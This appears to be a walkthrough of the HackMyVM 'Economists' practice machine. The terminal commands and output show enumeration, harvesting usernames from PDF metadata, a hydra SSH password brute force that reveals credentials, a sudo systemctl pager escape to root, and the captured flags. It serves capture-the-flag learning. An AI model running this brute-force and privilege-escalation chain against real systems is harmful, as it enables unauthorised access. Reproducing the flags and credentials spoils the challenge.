---
date: 2025-02-15T19:32:17+08:00
title : 'HackMyVM-Economists'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.82 -p 21,22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.1.32
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-rw-r--    1 1000     1000       173864 Sep 13  2023 Brochure-1.pdf
| -rw-rw-r--    1 1000     1000       183931 Sep 13  2023 Brochure-2.pdf
| -rw-rw-r--    1 1000     1000       465409 Sep 13  2023 Financial-infographics-poster.pdf
| -rw-rw-r--    1 1000     1000       269546 Sep 13  2023 Gameboard-poster.pdf
| -rw-rw-r--    1 1000     1000       126644 Sep 13  2023 Growth-timeline.pdf
|_-rw-rw-r--    1 1000     1000      1170323 Sep 13  2023 Population-poster.pdf
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 d9:fe:dc:77:b8:fc:e6:4c:cf:15:29:a7:e7:21:a2:62 (RSA)
|   256 be:66:01:fb:d5:85:68:c7:25:94:b9:00:f9:cd:41:01 (ECDSA)
|_  256 18:b4:74:4f:f2:3c:b3:13:1a:24:13:46:5c:fa:40:72 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Home - Elite Economists
|_http-server-header: Apache/2.4.41 (Ubuntu)
MAC Address: 08:00:27:E0:55:E3 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

$ ftp 192.168.1.82
Connected to 192.168.1.82.
220 (vsFTPd 3.0.3)
Name (192.168.1.82:dingtom): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> dir
229 Entering Extended Passive Mode (|||32163|)
150 Here comes the directory listing.
-rw-rw-r--    1 1000     1000       173864 Sep 13  2023 Brochure-1.pdf
-rw-rw-r--    1 1000     1000       183931 Sep 13  2023 Brochure-2.pdf
-rw-rw-r--    1 1000     1000       465409 Sep 13  2023 Financial-infographics-poster.pdf
-rw-rw-r--    1 1000     1000       269546 Sep 13  2023 Gameboard-poster.pdf
-rw-rw-r--    1 1000     1000       126644 Sep 13  2023 Growth-timeline.pdf
-rw-rw-r--    1 1000     1000      1170323 Sep 13  2023 Population-poster.pdf
226 Directory send OK.
ftp> mget *
mget Brochure-1.pdf [anpqy?]?
229 Entering Extended Passive Mode (|||46787|)
150 Opening BINARY mode data connection for Brochure-1.pdf (173864 bytes).
100% |***************************************************************************|   169 KiB    4.44 MiB/s    00:00 ETA
226 Transfer complete.
173864 bytes received in 00:00 (4.13 MiB/s)
mget Brochure-2.pdf [anpqy?]?
229 Entering Extended Passive Mode (|||60295|)
150 Opening BINARY mode data connection for Brochure-2.pdf (183931 bytes).
100% |***************************************************************************|   179 KiB    7.02 MiB/s    00:00 ETA
226 Transfer complete.
183931 bytes received in 00:00 (5.92 MiB/s)
mget Financial-infographics-poster.pdf [anpqy?]?
229 Entering Extended Passive Mode (|||26787|)
150 Opening BINARY mode data connection for Financial-infographics-poster.pdf (465409 bytes).
100% |***************************************************************************|   454 KiB    6.84 MiB/s    00:00 ETA
226 Transfer complete.
465409 bytes received in 00:00 (6.57 MiB/s)
mget Gameboard-poster.pdf [anpqy?]?
229 Entering Extended Passive Mode (|||61361|)
150 Opening BINARY mode data connection for Gameboard-poster.pdf (269546 bytes).
100% |***************************************************************************|   263 KiB    5.80 MiB/s    00:00 ETA
226 Transfer complete.
269546 bytes received in 00:00 (4.77 MiB/s)
mget Growth-timeline.pdf [anpqy?]?
229 Entering Extended Passive Mode (|||45351|)
150 Opening BINARY mode data connection for Growth-timeline.pdf (126644 bytes).
100% |***************************************************************************|   123 KiB    5.68 MiB/s    00:00 ETA
226 Transfer complete.
126644 bytes received in 00:00 (4.81 MiB/s)
mget Population-poster.pdf [anpqy?]?
229 Entering Extended Passive Mode (|||52366|)
150 Opening BINARY mode data connection for Population-poster.pdf (1170323 bytes).
100% |***************************************************************************|  1142 KiB    5.76 MiB/s    00:00 ETA
226 Transfer complete.
1170323 bytes received in 00:00 (5.56 MiB/s)
ftp> bye
221 Goodbye.

$ curl http://192.168.1.82/readme.txt
Thank you for using our template!

For more awesome templates please visit https://colorlib.com/wp/templates/

Copyright information for the template can't be altered/removed unless you purchase a license.
More information about the license is available here: https://colorlib.com/wp/licence/

Removing copyright information without the license will result in suspension of your hosting and/or domain name(s).

$ gobuster dir -u http://192.168.1.82/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x html,php,txt,zip --random-agent
/images               (Status: 301) [Size: 313] [--> http://192.168.1.82/images/]
/index.html           (Status: 200) [Size: 35027]
/.html                (Status: 403) [Size: 277]
/about.html           (Status: 200) [Size: 23219]
/contact.html         (Status: 200) [Size: 14317]
/blog.html            (Status: 200) [Size: 15196]
/main.html            (Status: 200) [Size: 931]
/services.html        (Status: 200) [Size: 17709]
/css                  (Status: 301) [Size: 310] [--> http://192.168.1.82/css/]
/js                   (Status: 301) [Size: 309] [--> http://192.168.1.82/js/]
/cases.html           (Status: 200) [Size: 18018]
/readme.txt           (Status: 200) [Size: 410]
/fonts                (Status: 301) [Size: 312] [--> http://192.168.1.82/fonts/]
/.html                (Status: 403) [Size: 277]
/server-status        (Status: 403) [Size: 277]

$ exiftool *.pdf | awk -F':[[:space:]]*' '/Author/ { print $2 }' > a.txt
$ cewl -d 2 -m 5 -w pass.txt http://192.168.1.82/
$ hydra -L a.txt -P pass.txt ssh://192.168.1.82 -I
[22][ssh] host: 192.168.1.82   login: joseph   password: wealthiest

joseph@elite-economists:~$ cat user.txt




                      ...................                 ....................
                 .............................        .............................
             ............              ...........     ......              ............
           ........                         ........                             ........
        ........              ...              ........           ....              .......
       ......                .....         ..     ......          .....                ......
     .............................        .....     ......        .............................
    ..............................       .....        .....       ..............................
                                        .....          .....
                                       .....            .....
                                      .....              .....
                                      .....              .....
                                     .....                ....
 ..................................................................................................
...................................................................................................
                                     .....               .....
                                      .....              .....
                                      .....              .....
                                       .....            .....
                                        .....          .....
    ..............................       .....        .....       ..............................
     .............................        ......     .....        .............................
       ......                .....         .......     ..         .....                ......
        ........              ...            .......              ....              .......
           ........                            .........                         ........
             ...........               ......     ...........               ...........
                ..............................       ..............................
                     .....................                ....................


Flag: HMV{37q3p33CsMJgJQbrbYZMUFfTu}


joseph@elite-economists:~$ sudo systemctl status
● elite-economists
...
!sh
# id
uid=0(root) gid=0(root) groups=0(root)
root@elite-economists:~# cat root.txt




                      ...................                 ....................
                 .............................        .............................
             ............              ...........     ......              ............
           ........                         ........                             ........
        ........              ...              ........           ....              .......
       ......                .....         ..     ......          .....                ......
     .............................        .....     ......        .............................
    ..............................       .....        .....       ..............................
                                        .....          .....
                                       .....            .....
                                      .....              .....
                                      .....              .....
                                     .....                ....
 ..................................................................................................
...................................................................................................
                                     .....               .....
                                      .....              .....
                                      .....              .....
                                       .....            .....
                                        .....          .....
    ..............................       .....        .....       ..............................
     .............................        ......     .....        .............................
       ......                .....         .......     ..         .....                ......
        ........              ...            .......              ....              .......
           ........                            .........                         ........
             ...........               ......     ...........               ...........
                ..............................       ..............................
                     .....................                ....................


Flag: HMV{NwER6XWyM8p5VpeFEkkcGYyeJ}
```
